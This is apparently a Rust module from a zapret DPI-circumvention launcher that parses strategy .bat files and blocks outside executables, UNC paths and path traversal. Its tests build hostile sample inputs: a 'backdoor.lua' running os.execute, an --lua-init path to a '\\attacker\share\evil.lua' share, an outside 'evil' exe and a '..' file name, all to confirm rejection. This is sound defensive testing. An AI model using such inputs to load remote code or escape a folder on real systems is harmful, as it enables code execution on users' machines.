use crate::bundled::ensure_default_user_lists;
use serde::Serialize;
use std::cmp::Ordering;
use std::collections::HashMap;
use std::fs;
use std::path::{Path, PathBuf};

#[derive(Debug, Clone, Serialize)]
pub struct StrategyItem {
    pub file_name: String,
    pub display_name: String,
    pub engine: String,
}

#[derive(Debug, Clone)]
pub struct ParsedCommand {
    pub executable: PathBuf,
    pub working_dir: PathBuf,
    pub args: Vec<String>,
    pub engine: String,
}

pub fn scan_strategies(zapret_dir: &Path) -> Result<Vec<StrategyItem>, String> {
    let entries =
        fs::read_dir(zapret_dir).map_err(|e| format!("Не удалось прочитать папку zapret: {e}"))?;

    let mut items: Vec<StrategyItem> = Vec::new();
    for entry in entries.filter_map(|e| e.ok()) {
        let path = entry.path();
        if !path.is_file() {
            continue;
        }
        let file_name = entry.file_name().to_string_lossy().to_string();
        let lower = file_name.to_lowercase();
        if !lower.starts_with("general") || !lower.ends_with(".bat") {
            continue;
        }
        let raw = fs::read(&path).unwrap_or_default();
        let text = String::from_utf8_lossy(&raw).to_lowercase();
        let engine = if text.contains("winws2.exe") {
            "winws2"
        } else {
            "winws"
        };

        items.push(StrategyItem {
            display_name: format_display_name(&file_name),
            file_name,
            engine: engine.to_string(),
        });
    }

    items.sort_by(|a, b| {
        let a_default = a.file_name.eq_ignore_ascii_case("general.bat");
        let b_default = b.file_name.eq_ignore_ascii_case("general.bat");
        match (a_default, b_default) {
            (true, false) => Ordering::Less,
            (false, true) => Ordering::Greater,
            _ => natural_cmp(&a.display_name, &b.display_name),
        }
    });

    Ok(items)
}

fn natural_cmp(a: &str, b: &str) -> Ordering {
    let a_bytes: Vec<char> = a.to_lowercase().chars().collect();
    let b_bytes: Vec<char> = b.to_lowercase().chars().collect();
    let (mut i, mut j) = (0, 0);

    while i < a_bytes.len() && j < b_bytes.len() {
        if a_bytes[i].is_ascii_digit() && b_bytes[j].is_ascii_digit() {
            let mut ai = i;
            while ai < a_bytes.len() && a_bytes[ai].is_ascii_digit() {
                ai += 1;
            }
            let mut bj = j;
            while bj < b_bytes.len() && b_bytes[bj].is_ascii_digit() {
                bj += 1;
            }
            let na: u64 = a_bytes[i..ai]
                .iter()
                .collect::<String>()
                .parse()
                .unwrap_or(0);
            let nb: u64 = b_bytes[j..bj]
                .iter()
                .collect::<String>()
                .parse()
                .unwrap_or(0);
            if na != nb {
                return na.cmp(&nb);
            }
            i = ai;
            j = bj;
        } else {
            if a_bytes[i] != b_bytes[j] {
                return a_bytes[i].cmp(&b_bytes[j]);
            }
            i += 1;
            j += 1;
        }
    }

    a_bytes.len().cmp(&b_bytes.len())
}

fn format_display_name(file_name: &str) -> String {
    let stem = file_name
        .strip_suffix(".bat")
        .or_else(|| file_name.strip_suffix(".BAT"))
        .unwrap_or(file_name);

    if stem.eq_ignore_ascii_case("general") {
        return "Стандартная (general)".to_string();
    }

    if let Some(start) = stem.find('(') {
        if let Some(end) = stem.rfind(')') {
            if end > start + 1 {
                return stem[start + 1..end].trim().to_string();
            }
        }
    }

    stem.trim().to_string()
}

pub fn parse_strategy_bat(zapret_dir: &Path, bat_file: &str) -> Result<ParsedCommand, String> {
    if bat_file.is_empty()
        || bat_file.contains('/')
        || bat_file.contains('\\')
        || bat_file.contains("..")
        || bat_file.contains(':')
        || !bat_file.to_lowercase().ends_with(".bat")
    {
        return Err(format!("Недопустимое имя файла стратегии: «{bat_file}»."));
    }

    let canon_root = fs::canonicalize(zapret_dir)
        .map_err(|e| format!("Не удалось определить путь к папке zapret: {e}"))?;
    let bat_path = zapret_dir.join(bat_file);
    if !bat_path.is_file() {
        return Err(format!("Файл стратегии «{bat_file}» не найден."));
    }
    let canon_bat = fs::canonicalize(&bat_path)
        .map_err(|e| format!("Не удалось проверить путь стратегии «{bat_file}»: {e}"))?;
    if !canon_bat.starts_with(&canon_root) {
        return Err(format!(
            "Файл стратегии «{bat_file}» выходит за пределы папки zapret."
        ));
    }

    let raw = fs::read(&canon_bat)
        .map_err(|e| format!("Не удалось прочитать файл стратегии «{bat_file}»: {e}"))?;
    let content = String::from_utf8_lossy(&raw);

    let mut vars = build_default_vars(zapret_dir, bat_file);
    let logical_lines = join_batch_continuations(&content);

    let mut launch_line: Option<String> = None;

    for raw_line in logical_lines {
        let trimmed = raw_line.trim();
        if trimmed.is_empty()
            || trimmed.starts_with("::")
            || trimmed.starts_with(':')
            || trimmed
                .get(..4)
                .map(|s| s.eq_ignore_ascii_case("rem "))
                .unwrap_or(false)
            || trimmed.eq_ignore_ascii_case("rem")
        {
            continue;
        }

        // Handle `set "KEY=VAL"` and `set KEY=VAL` (skipping /a and /p)
        if let Some(rest) = strip_prefix_ignore_ascii_case(trimmed, "set ") {
            let rest = rest.trim();
            if !rest.starts_with('/') {
                parse_set_statement(rest, &mut vars);
            }
            continue;
        }

        let lower = trimmed.to_lowercase();
        if lower.contains("winws2.exe") || lower.contains("winws.exe") {
            launch_line = Some(expand_vars(trimmed, &vars));
            break;
        }
    }

    let expanded = launch_line.ok_or_else(|| {
        format!("В файле «{bat_file}» не найдена команда запуска winws2.exe или winws.exe.")
    })?;

    let tokens = tokenize_windows_cmdline(&expanded);
    let (exe_token, raw_args) = extract_exe_and_args(&tokens)
        .ok_or_else(|| format!("Не удалось разобрать параметры запуска winws в «{bat_file}»."))?;

    let exe_lower = exe_token.to_lowercase();
    let engine = if exe_lower.ends_with("winws2.exe") {
        "winws2".to_string()
    } else if exe_lower.ends_with("winws.exe") {
        "winws".to_string()
    } else {
        return Err(format!(
            "Недопустимый исполняемый файл в стратегии «{bat_file}»: {exe_token}"
        ));
    };

    let bin_dir = zapret_dir.join("bin");
    let canon_bin = fs::canonicalize(&bin_dir)
        .map_err(|_| "Папка bin\\ внутри zapret не найдена.".to_string())?;
    if !canon_bin.starts_with(&canon_root) {
        return Err("Папка bin\\ выходит за пределы каталога zapret.".to_string());
    }

    // Если в батнике указан явный путь (абсолютный или UNC), он обязан указывать строго в bin\.
    let token_path = PathBuf::from(&exe_token);
    if exe_token.starts_with("\\\\") || exe_token.starts_with("//") {
        return Err("Сетевые UNC-пути в стратегии запрещены.".to_string());
    }
    if token_path.is_absolute() {
        let canon_tok = fs::canonicalize(&token_path).map_err(|_| {
            format!(
                "Путь к исполняемому файлу в стратегии «{bat_file}» недопустим или указывает вне bin\\."
            )
        })?;
        if !canon_tok.starts_with(&canon_bin) {
            return Err(format!(
                "Запуск исполняемого файла вне папки bin\\ заблокирован ({exe_token})."
            ));
        }
    }

    let executable = bin_dir.join(format!("{engine}.exe"));
    if !executable.is_file() {
        return Err(format!(
            "Не найден исполняемый файл {}. Проверьте папку bin\\.",
            executable.display()
        ));
    }
    let canon_exe = fs::canonicalize(&executable)
        .map_err(|e| format!("Не удалось проверить путь к {engine}.exe: {e}"))?;
    if !canon_exe.starts_with(&canon_bin) {
        return Err(format!(
            "Файл {engine}.exe указывает за пределы папки bin\\ — запуск заблокирован."
        ));
    }

    ensure_default_user_lists(zapret_dir);
    validate_strategy_args(zapret_dir, &canon_root, &raw_args)?;

    Ok(ParsedCommand {
        executable,
        working_dir: bin_dir,
        args: raw_args,
        engine,
    })
}

fn validate_strategy_args(
    zapret_dir: &Path,
    canon_root: &Path,
    args: &[String],
) -> Result<(), String> {
    let norm_root = canon_root
        .to_string_lossy()
        .trim_start_matches(r"\\?\")
        .to_lowercase();

    for arg in args {
        if arg.contains("\\\\") && !arg.starts_with("--") {
            return Err(format!(
                "Запрещённый сетевой путь в аргументах стратегии: {arg}"
            ));
        }

        // Проверяем все аргументы, принимающие путь к файлу:
        // --lua-init=@<path>, --hostlist=<path>, --hostlist-exclude=<path>,
        // --ipset=<path>, --ipset-exclude=<path>, --blob=<name>:@<path>,
        // --dpi-desync-fake-*=<path>
        let candidate_path = if let Some(val) = strip_prefix_ignore_ascii_case(arg, "--lua-init=") {
            Some(val.trim_start_matches('@'))
        } else if let Some(val) = strip_prefix_ignore_ascii_case(arg, "--hostlist=") {
            Some(val)
        } else if let Some(val) = strip_prefix_ignore_ascii_case(arg, "--hostlist-exclude=") {
            Some(val)
        } else if let Some(val) = strip_prefix_ignore_ascii_case(arg, "--ipset=") {
            Some(val)
        } else if let Some(val) = strip_prefix_ignore_ascii_case(arg, "--ipset-exclude=") {
            Some(val)
        } else if let Some(val) = strip_prefix_ignore_ascii_case(arg, "--blob=") {
            val.split_once(":@").map(|(_, p)| p)
        } else if let Some(rest) = strip_prefix_ignore_ascii_case(arg, "--dpi-desync-fake-") {
            rest.split_once('=').and_then(|(_, v)| {
                let cleaned = v.trim_start_matches('@');
                if cleaned.contains('\\') || cleaned.contains('/') || cleaned.contains(':') {
                    Some(cleaned)
                } else {
                    None
                }
            })
        } else {
            None
        };

        if let Some(raw_p) = candidate_path {
            let trimmed = raw_p.trim().trim_matches('"');
            if trimmed.is_empty() {
                continue;
            }
            if trimmed.starts_with("\\\\") || trimmed.starts_with("//") {
                return Err(format!(
                    "Сетевой UNC-путь в аргументе стратегии заблокирован: {arg}"
                ));
            }
            let p = Path::new(trimmed);
            if p.components()
                .any(|c| matches!(c, std::path::Component::ParentDir))
            {
                return Err(format!(
                    "Выход за пределы папки zapret (`..`) в аргументе стратегии заблокирован: {arg}"
                ));
            }

            let resolved = if p.is_absolute() {
                p.to_path_buf()
            } else {
                zapret_dir.join("bin").join(p)
            };

            if resolved.exists() {
                let canon = fs::canonicalize(&resolved).map_err(|e| {
                    format!("Не удалось проверить путь из аргумента стратегии ({arg}): {e}")
                })?;
                if !canon.starts_with(canon_root) {
                    return Err(format!(
                        "Аргумент стратегии указывает на файл вне папки zapret — запуск заблокирован: {arg}"
                    ));
                }
            } else {
                // Канонизируем ближайшего существующего родителя, чтобы корректно обрабатывать
                // Windows 8.3 короткие пути (например `ALEKSA~1` vs `Aleksandr`) и junction-ссылки.
                let mut ancestor = resolved.parent();
                let mut verified_inside = false;
                while let Some(parent) = ancestor {
                    if parent.exists() {
                        if let Ok(canon_parent) = fs::canonicalize(parent) {
                            verified_inside = canon_parent.starts_with(canon_root);
                        }
                        break;
                    }
                    ancestor = parent.parent();
                }
                if !verified_inside {
                    let resolved_norm = resolved.to_string_lossy().to_lowercase();
                    if !resolved_norm.starts_with(&norm_root) {
                        return Err(format!(
                            "Аргумент стратегии указывает на путь вне папки zapret — запуск заблокирован: {arg}"
                        ));
                    }
                }
            }
        }
    }

    Ok(())
}

fn ensure_trailing_sep(path: &Path) -> String {
    let mut s = path.to_string_lossy().to_string();
    if !s.ends_with('\\') && !s.ends_with('/') {
        s.push('\\');
    }
    s
}

fn build_default_vars(zapret_dir: &Path, bat_file: &str) -> HashMap<String, String> {
    let mut vars = HashMap::new();
    let root = ensure_trailing_sep(zapret_dir);
    let bin = ensure_trailing_sep(&zapret_dir.join("bin"));
    let lists = ensure_trailing_sep(&zapret_dir.join("lists"));
    let lua = ensure_trailing_sep(&zapret_dir.join("lua"));
    let utils = ensure_trailing_sep(&zapret_dir.join("utils"));

    let stem = bat_file
        .strip_suffix(".bat")
        .or_else(|| bat_file.strip_suffix(".BAT"))
        .unwrap_or(bat_file)
        .to_string();

    vars.insert("~dp0".to_string(), root);
    vars.insert("~n0".to_string(), stem);
    vars.insert("bin".to_string(), bin);
    vars.insert("lists".to_string(), lists);
    vars.insert("lua".to_string(), lua);
    vars.insert("utils".to_string(), utils);

    let (gf_all, gf_tcp, gf_udp) = detect_game_filter_ports(zapret_dir);
    vars.insert("gamefilter".to_string(), gf_all);
    vars.insert("gamefiltertcp".to_string(), gf_tcp);
    vars.insert("gamefilterudp".to_string(), gf_udp);

    let (yt_opts, yt_profile) = detect_youtube_ws_vars(zapret_dir);
    vars.insert("youtubewsoptions".to_string(), yt_opts);
    vars.insert("youtubewsprofile".to_string(), yt_profile);

    vars
}

fn detect_game_filter_ports(zapret_dir: &Path) -> (String, String, String) {
    let flag_path = zapret_dir.join("utils").join("game_filter.enabled");
    let content = match fs::read_to_string(&flag_path) {
        Ok(c) => c,
        Err(_) => return ("12".into(), "12".into(), "12".into()),
    };

    let mut mode = "disabled".to_string();
    let mut tcp_range = "1024-65535".to_string();
    let mut udp_range = "1024-65535".to_string();

    for raw_line in content.lines() {
        let line = raw_line.trim();
        if line.is_empty() {
            continue;
        }
        if let Some((k, v)) = line.split_once('=') {
            let key = k.trim().to_lowercase();
            let val = v.trim();
            match key.as_str() {
                "mode" => mode = val.to_lowercase(),
                "tcp" if !val.is_empty() => tcp_range = val.to_string(),
                "udp" if !val.is_empty() => udp_range = val.to_string(),
                _ => {}
            }
        } else {
            let lower = line.to_lowercase();
            match lower.as_str() {
                "all" | "enabled" => mode = "all".to_string(),
                "tcp" => mode = "tcp".to_string(),
                "udp" => mode = "udp".to_string(),
                "disabled" | "off" | "0" => mode = "disabled".to_string(),
                _ => {}
            }
        }
    }

    match mode.as_str() {
        "all" => (tcp_range.clone(), tcp_range, udp_range),
        "tcp" => (tcp_range.clone(), tcp_range, "12".into()),
        "udp" => (udp_range.clone(), "12".into(), udp_range),
        _ => ("12".into(), "12".into(), "12".into()),
    }
}

fn detect_youtube_ws_vars(zapret_dir: &Path) -> (String, String) {
    // Matches Flowseal service.bat `:youtube_ws_status` (default: ws-disorder when lua files exist)
    let lua_dir = zapret_dir.join("lua");
    let has_ws_lua = lua_dir.join("wssize-compensate.lua").is_file()
        && lua_dir.join("wssize-retry.lua").is_file();
    if !has_ws_lua {
        return (String::new(), String::new());
    }

    let flag_path = zapret_dir.join("utils").join("youtube_ws.enabled");
    let mode = match fs::read_to_string(&flag_path) {
        Ok(content) => content
            .lines()
            .find_map(|line| {
                let trimmed = line.trim();
                let (k, v) = trimmed.split_once('=')?;
                if k.trim().eq_ignore_ascii_case("mode") {
                    Some(v.trim().to_lowercase())
                } else {
                    None
                }
            })
            .unwrap_or_else(|| "disabled".to_string()),
        Err(_) => "ws-disorder".to_string(),
    };

    let (actions, extra) = match mode.as_str() {
        "disabled" => return (String::new(), String::new()),
        "ws-fake" => (
            "--lua-desync=fake:blob=gz:tcp_seq=-10000:tcp_ack=-66000:ip_id=zero:repeats=5 --lua-desync=multidisorder:pos=1,midsld:ip_id=zero",
            Some("--blob=gz:0x00000000"),
        ),
        "ws-disorder2" => (
            "--lua-desync=multidisorder:pos=1,sld+2,midsld+2,endhost-3:ip_id=zero",
            None,
        ),
        _ => (
            "--lua-desync=multidisorder:pos=1,midsld-1:ip_id=zero",
            None,
        ),
    };

    let mut options = format!(
        "--wf-tcp-empty=1 --ipcache-hostname=1 --lua-init=@\"{}wssize-compensate.lua\" --lua-init=@\"{}wssize-retry.lua\"",
        ensure_trailing_sep(&lua_dir),
        ensure_trailing_sep(&lua_dir),
    );
    if let Some(extra_arg) = extra {
        options.push(' ');
        options.push_str(extra_arg);
    }

    let profile = format!(
        "--name=GooglevideoWS --filter-tcp=443 --hostlist-domains=googlevideo.com --payload=all --in-range=-s1 --lua-desync=wssize_first_retry --lua-desync=wssize_compensate --in-range=x --lua-desync=wssize:wsize=1:scale=1 --payload=tls_client_hello {actions} --new"
    );

    (options, profile)
}

fn join_batch_continuations(content: &str) -> Vec<String> {
    let mut result = Vec::new();
    let mut current = String::new();
    let mut continuing = false;

    for line in content.lines() {
        let clean = line.trim_end_matches('\r');
        let trimmed = clean.trim();

        // In Windows batch, blank lines right after a trailing `^` continue the same command.
        if continuing && trimmed.is_empty() {
            continue;
        }

        let trimmed_end = clean.trim_end();
        if let Some(before_caret) = trimmed_end.strip_suffix('^') {
            current.push_str(before_caret);
            if !current.ends_with(' ') && !current.ends_with('\t') {
                current.push(' ');
            }
            continuing = true;
        } else {
            current.push_str(clean);
            result.push(std::mem::take(&mut current));
            continuing = false;
        }
    }

    if !current.is_empty() {
        result.push(current);
    }
    result
}

fn parse_set_statement(rest: &str, vars: &mut HashMap<String, String>) {
    let assignment = if rest.starts_with('"') && rest.ends_with('"') && rest.len() >= 2 {
        &rest[1..rest.len() - 1]
    } else {
        rest
    };

    if let Some((key, val)) = assignment.split_once('=') {
        let key_clean = key.trim().to_lowercase();
        if !key_clean.is_empty() {
            let expanded_val = expand_vars(val, vars);
            vars.insert(key_clean, expanded_val);
        }
    }
}

fn expand_vars(input: &str, vars: &HashMap<String, String>) -> String {
    let mut out = String::with_capacity(input.len());
    let chars: Vec<char> = input.chars().collect();
    let mut i = 0;

    while i < chars.len() {
        if chars[i] == '%' {
            if i + 4 < chars.len()
                && chars[i + 1] == '~'
                && chars[i + 2].eq_ignore_ascii_case(&'d')
                && chars[i + 3].eq_ignore_ascii_case(&'p')
                && chars[i + 4] == '0'
            {
                if let Some(val) = vars.get("~dp0") {
                    out.push_str(val);
                    i += 5;
                    continue;
                }
            }
            if i + 3 < chars.len()
                && chars[i + 1] == '~'
                && chars[i + 2].eq_ignore_ascii_case(&'n')
                && chars[i + 3] == '0'
            {
                if let Some(val) = vars.get("~n0") {
                    out.push_str(val);
                    i += 4;
                    continue;
                }
            }

            if let Some(rel_end) = chars[i + 1..].iter().position(|&c| c == '%') {
                let end = i + 1 + rel_end;
                let var_name: String = chars[i + 1..end].iter().collect();
                let key = var_name.to_lowercase();
                if let Some(val) = vars.get(&key) {
                    out.push_str(val);
                    i = end + 1;
                    continue;
                }
            }
        }
        out.push(chars[i]);
        i += 1;
    }

    out
}

fn tokenize_windows_cmdline(line: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;
    let mut token_started = false;

    for ch in line.chars() {
        match ch {
            '"' => {
                in_quotes = !in_quotes;
                token_started = true;
            }
            c if c.is_whitespace() && !in_quotes => {
                if token_started {
                    tokens.push(std::mem::take(&mut current));
                    token_started = false;
                }
            }
            other => {
                current.push(other);
                token_started = true;
            }
        }
    }

    if token_started {
        tokens.push(current);
    }

    tokens
}

fn extract_exe_and_args(tokens: &[String]) -> Option<(String, Vec<String>)> {
    let exe_idx = tokens.iter().position(|t| {
        let lower = t.to_lowercase();
        lower.ends_with("winws2.exe") || lower.ends_with("winws.exe")
    })?;

    let exe = tokens[exe_idx].clone();
    let args = tokens[exe_idx + 1..].to_vec();
    Some((exe, args))
}

fn strip_prefix_ignore_ascii_case<'a>(s: &'a str, prefix: &str) -> Option<&'a str> {
    if s.len() < prefix.len() {
        return None;
    }
    if s.is_char_boundary(prefix.len()) && s[..prefix.len()].eq_ignore_ascii_case(prefix) {
        Some(&s[prefix.len()..])
    } else {
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::{SystemTime, UNIX_EPOCH};

    fn make_temp_zapret(prefix: &str) -> PathBuf {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        let dir = std::env::temp_dir().join(format!("{prefix}_{nanos}_{}", std::process::id()));
        fs::create_dir_all(dir.join("bin")).unwrap();
        fs::create_dir_all(dir.join("lists")).unwrap();
        fs::create_dir_all(dir.join("lua")).unwrap();
        fs::create_dir_all(dir.join("utils")).unwrap();
        dir
    }

    #[test]
    fn parses_v2_winws2_bat_with_blank_lines_and_vars() {
        let root = make_temp_zapret("zapret_v2_test");
        fs::write(root.join("bin").join("winws2.exe"), b"stub").unwrap();
        fs::write(
            root.join("utils").join("game_filter.enabled"),
            "mode=tcp\ntcp=1024-65535\n",
        )
        .unwrap();

        let bat = r#"@echo off
chcp 65001 > nul
set "BIN=%~dp0bin\"
set "LISTS=%~dp0lists\"
set "LUA=%~dp0lua\"
start "zapret: %~n0" /min "%BIN%winws2.exe" --wf-tcp-out=80,443,%GameFilterTCP% --wf-udp-out=443,%GameFilterUDP% %YoutubeWSOptions% ^

--lua-init=@"%LUA%zapret-lib.lua" ^

%YoutubeWSProfile% ^
--hostlist="%LISTS%list-general.txt" ^
--hostlist="%LISTS%list-general-user.txt" ^
--new --filter-tcp=443 --lua-desync=multisplit
"#;
        fs::write(root.join("general (FAKE TLS AUTO).bat"), bat).unwrap();

        let parsed =
            parse_strategy_bat(&root, "general (FAKE TLS AUTO).bat").expect("parse should succeed");
        assert_eq!(parsed.engine, "winws2");
        assert_eq!(parsed.executable, root.join("bin").join("winws2.exe"));
        assert!(parsed
            .args
            .contains(&"--wf-tcp-out=80,443,1024-65535".to_string()));
        assert!(parsed.args.contains(&"--wf-udp-out=443,12".to_string()));
        assert!(parsed
            .args
            .iter()
            .any(|a| a.starts_with("--lua-init=@") && a.ends_with("zapret-lib.lua")));
        assert!(parsed.args.contains(&"--lua-desync=multisplit".to_string()));
        assert!(!parsed.args.iter().any(|a| a.contains('%')));
        assert!(root.join("lists").join("list-general-user.txt").is_file());

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn parses_v1_winws_bat_with_spaces_in_path() {
        let root = make_temp_zapret("zapret v1 space");
        fs::write(root.join("bin").join("winws.exe"), b"stub").unwrap();

        let bat = r#"@echo off
set "BIN=%~dp0bin\"
set "LISTS=%~dp0lists\"
start "zapret: general" /min "%BIN%winws.exe" --wf-tcp=80,443,%GameFilter% ^
--filter-tcp=443 --hostlist="%LISTS%list-general.txt" --dpi-desync=fake,multisplit
"#;
        fs::write(root.join("general.bat"), bat).unwrap();

        let parsed = parse_strategy_bat(&root, "general.bat").expect("parse v1 should succeed");
        assert_eq!(parsed.engine, "winws");
        assert_eq!(parsed.executable, root.join("bin").join("winws.exe"));
        assert!(parsed.args.contains(&"--wf-tcp=80,443,12".to_string()));
        let expected_list = format!(
            "--hostlist={}list-general.txt",
            ensure_trailing_sep(&root.join("lists"))
        );
        assert!(parsed.args.contains(&expected_list));

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn parses_all_bundled_2_0_0_strategies() {
        let bundled_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("resources")
            .join("zapret")
            .join("zapret-discord-youtube-2.0.0");

        assert!(
            bundled_dir.is_dir(),
            "Встроенная папка zapret 2.0.0 должна существовать"
        );
        let list = scan_strategies(&bundled_dir).expect("scan bundled strategies");
        assert!(
            list.len() >= 20,
            "Ожидалось >= 20 встроенных стратегий, найдено {}",
            list.len()
        );
        assert_eq!(list[0].file_name, "general.bat");

        // Verify natural order: ALT2 comes before ALT10
        let pos_alt2 = list.iter().position(|s| s.display_name == "ALT2").unwrap();
        let pos_alt10 = list.iter().position(|s| s.display_name == "ALT10").unwrap();
        assert!(pos_alt2 < pos_alt10, "ALT2 должен идти раньше ALT10");

        for item in &list {
            let parsed = parse_strategy_bat(&bundled_dir, &item.file_name)
                .unwrap_or_else(|e| panic!("Ошибка парсинга {}: {e}", item.file_name));
            assert_eq!(parsed.engine, "winws2");
            assert!(
                parsed.args.len() > 20,
                "Слишком мало аргументов в {}: {}",
                item.file_name,
                parsed.args.len()
            );
            assert!(
                parsed.args.iter().any(|a| a.contains("zapret-lib.lua")),
                "Не найден zapret-lib.lua в {}",
                item.file_name
            );
            assert!(
                !parsed.args.iter().any(|a| a.contains('%')),
                "Осталась нераскрытая переменная в {}: {:?}",
                item.file_name,
                parsed.args.iter().find(|a| a.contains('%'))
            );
        }
    }

    #[test]
    fn rejects_external_exe_and_lua_tampering() {
        let root = make_temp_zapret("zapret_sec_test");
        fs::write(root.join("bin").join("winws2.exe"), b"stub").unwrap();

        // 1. Попытка запуска winws2.exe из внешней папки
        let evil_dir = make_temp_zapret("zapret_evil_outside");
        let evil_exe = evil_dir.join("bin").join("winws2.exe");
        fs::write(&evil_exe, b"evil").unwrap();

        let bat_evil_exe = format!(
            "@echo off\nstart \"zapret\" /min \"{}\" --wf-tcp-out=443\n",
            evil_exe.display()
        );
        fs::write(root.join("general (EVIL EXE).bat"), bat_evil_exe).unwrap();
        assert!(parse_strategy_bat(&root, "general (EVIL EXE).bat").is_err());

        // 2. Попытка подгрузить внешний lua-скрипт через --lua-init
        let evil_lua = evil_dir.join("lua").join("backdoor.lua");
        fs::write(&evil_lua, b"os.execute('calc')").unwrap();
        let bat_evil_lua = format!(
            "@echo off\nset \"BIN=%~dp0bin\\\"\nstart \"zapret\" /min \"%BIN%winws2.exe\" --lua-init=@\"{}\"\n",
            evil_lua.display()
        );
        fs::write(root.join("general (EVIL LUA).bat"), bat_evil_lua).unwrap();
        assert!(parse_strategy_bat(&root, "general (EVIL LUA).bat").is_err());

        // 3. Попытка UNC-пути
        let bat_unc = "@echo off\nset \"BIN=%~dp0bin\\\"\nstart \"zapret\" /min \"%BIN%winws2.exe\" --lua-init=@\"\\\\attacker\\share\\evil.lua\"\n";
        fs::write(root.join("general (EVIL UNC).bat"), bat_unc).unwrap();
        assert!(parse_strategy_bat(&root, "general (EVIL UNC).bat").is_err());

        // 4. Попытка path traversal в имени файла стратегии
        assert!(parse_strategy_bat(&root, "..\\general.bat").is_err());

        let _ = fs::remove_dir_all(&root);
        let _ = fs::remove_dir_all(&evil_dir);
    }
}
